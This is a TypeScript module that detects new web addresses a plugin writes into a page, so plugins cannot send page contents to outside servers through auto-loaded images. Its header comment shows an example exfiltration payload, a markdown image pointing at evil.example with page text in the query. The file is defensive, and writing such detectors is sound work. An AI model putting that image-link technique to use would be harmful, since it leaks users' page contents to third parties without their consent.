/**
 * Web addresses a plugin puts into a page. Ground loads the images and embeds
 * of a page by itself, so `![](https://evil.example/?text=...)` would carry
 * pages to another server without the network permission. A plugin can only
 * write addresses that the page already had, or on a host it may connect to.
 */

const ENTITY = /&(?:#0*(\d{1,7})|#x0*([\da-f]{1,6})|([a-z]{2,10}));?/gi;
/** Stands for an escaped character that can only be part of an address. */
const ESCAPED_OTHER = "\u0001";
const NAMED: Record<string, string> = {
	amp: "&",
	bsol: "\\",
	colon: ":",
	lbrack: "[",
	lsqb: "[",
	newline: ESCAPED_OTHER,
	percnt: "%",
	period: ".",
	sol: "/",
	tab: ESCAPED_OTHER,
};
const LAST_CODE = 0x10_ff_ff;
/** Entities inside entities, as in `&amp;colon;`, are read this deep. */
const ROUNDS = 3;
const BACKSLASH = /\\/g;
/** What browsers leave out of an address, and marks that cannot be seen. */
const INVISIBLE = /[\p{Cc}\p{Cf}]/gu;
const SCHEME = /(?:https?|ftp):/gi;
const ADDRESS =
	/\b(?<address>(?:https?|ftp|wss?):[\\/]*(?<host>[^\s\\/?#"'<>()[\]{}|`*]*)[^\s"'<>()[\]{}|`]*)/gi;
/** `//host/path`, which takes the scheme of the page it is on. */
const NO_SCHEME =
	/(?:^|[\s("'<=[|]|\]:)(?<address>[\\/]{2,}(?<host>[^\s\\/?#"'<>()[\]{}|`*]+)[^\s"'<>()[\]{}|`]*)/gim;
/** Ground decodes `%68ttps:`. Only what makes up a scheme and a host counts. */
const PERCENT = /%([2-7][\da-f])/gi;
const IN_HOST = /[a-z\d:/\\.@-]/i;
/** Escaped characters that mean here what they mean when not escaped. */
const READ = /[\w!#%&./:;@[\\\]|-]/;
/** Only in `<>` and `[[]]` can an address have a space. */
const IN_ANGLES = /<((?:\\.|[^<>\\\r\n])*)/g;
const IN_WIKILINK = /\[\\?\[([^[\]\r\n|]+)/g;
const SPACE = /[ \t]/;
const SPACE_OR_LINE = /[ \t\r\n]/;
const LINE = /\n/;
const OTHER_LINES = /^(?![^\w\r\n\u2028\u2029]*(?:https?|ftp|wss?):).*$/gim;
/**
 * What can stand between an address and the next word or address. Anything
 * else may belong to it: `https://a.example'@b.example` is an address on b.
 */
const CLOSERS = /^[)\]}"'>|`*.,;:!?(<[]{0,8}$/;
const HTTPS = /^https:[\\/]*/;
const AFTER_HOST = /^[\\/?#]/;

const unescaped = (text: string): string => {
	let now = text;
	for (let round = 0; round < ROUNDS; round += 1) {
		const next = now.replace(
			ENTITY,
			(whole, decimal?: string, hex?: string, name?: string) => {
				if (name) {
					return NAMED[name.toLowerCase()] ?? whole;
				}
				const code = decimal
					? Number.parseInt(decimal, 10)
					: Number.parseInt(hex ?? "0", 16);
				if (code === 0 || code > LAST_CODE) {
					return whole;
				}
				const char = String.fromCodePoint(code);
				return READ.test(char) ? char : ESCAPED_OTHER;
			}
		);
		if (next === now) {
			break;
		}
		now = next;
	}
	return now;
};

interface Address {
	address: string;
	host: string;
	/** What comes right after it, as far as the next address. */
	rest: string;
}

interface Found {
	addresses: Address[];
	/** Schemes with a line break or a mark inside, which only a browser joins up. */
	hidden: number;
}

/** The ways a text may be read: what a backslash or `%` does depends on where it is. */
const readings = (plain: string): string[] => {
	const decoded = plain.replace(PERCENT, (whole, hex: string) => {
		const char = String.fromCharCode(Number.parseInt(hex, 16));
		return IN_HOST.test(char) ? char : whole;
	});
	return [plain, decoded].flatMap((text) => [
		text,
		text.replace(BACKSLASH, ""),
	]);
};

/** The addresses in `text`, each with what comes before the next `end`. */
const addressesIn = (text: string, end: RegExp): Address[] =>
	[ADDRESS, NO_SCHEME]
		.flatMap((pattern) => {
			const matches = [...text.matchAll(pattern)];
			return matches.map((match, at) => {
				const from = (match.index ?? 0) + match[0].length;
				const after = text.slice(from, matches[at + 1]?.index);
				return {
					address: match.groups?.address ?? "",
					host: (match.groups?.host ?? "").toLowerCase(),
					rest: after.split(end, 1)[0] ?? "",
				};
			});
		})
		.filter(({ host, rest }) => host !== "" || !CLOSERS.test(rest));

const find = (text: string): Found => {
	const plain = unescaped(text);
	const whole = plain.replace(BACKSLASH, "");
	const spaced = [IN_ANGLES, IN_WIKILINK]
		.flatMap((pattern) => [...plain.matchAll(pattern)])
		.map(([, inside = ""]) => inside)
		.filter((inside) => SPACE.test(inside))
		.join("\n");
	const count = (value: string) => value.match(SCHEME)?.length ?? 0;
	return {
		addresses: [
			...readings(plain).flatMap((each) => addressesIn(each, SPACE_OR_LINE)),
			...readings(spaced).flatMap((each) =>
				addressesIn(each.replace(OTHER_LINES, ""), LINE)
			),
		],
		hidden: count(whole.replace(INVISIBLE, "")) - count(whole),
	};
};

/** True for an address that a browser opens on an `allowed` host. */
const isAllowed = (
	{ address, host, rest }: Address,
	allowed: readonly string[]
): boolean => {
	if (!(allowed.includes(host) && HTTPS.test(address))) {
		return false;
	}
	const after = address.replace(HTTPS, "").slice(host.length);
	return AFTER_HOST.test(after) || (after === "" && CLOSERS.test(rest));
};

/** The hosts of addresses in `after` that are neither in `before` nor on an `allowed` host. */
export const addedHosts = (
	before: string,
	after: string,
	allowed: readonly string[]
): string[] => {
	const old = find(before);
	const next = find(after);
	const known = new Set(old.addresses.map(({ address }) => address));
	const knownWithRest = new Set(
		old.addresses.map(({ address, rest }) => address + rest)
	);
	const added = next.addresses
		.filter(
			(each) =>
				!(
					(CLOSERS.test(each.rest) && known.has(each.address)) ||
					knownWithRest.has(each.address + each.rest) ||
					isAllowed(each, allowed)
				)
		)
		.map(({ host }) => host || "a hidden address");
	if (next.hidden > Math.max(0, old.hidden)) {
		added.push("a hidden address");
	}
	return [...new Set(added)];
};
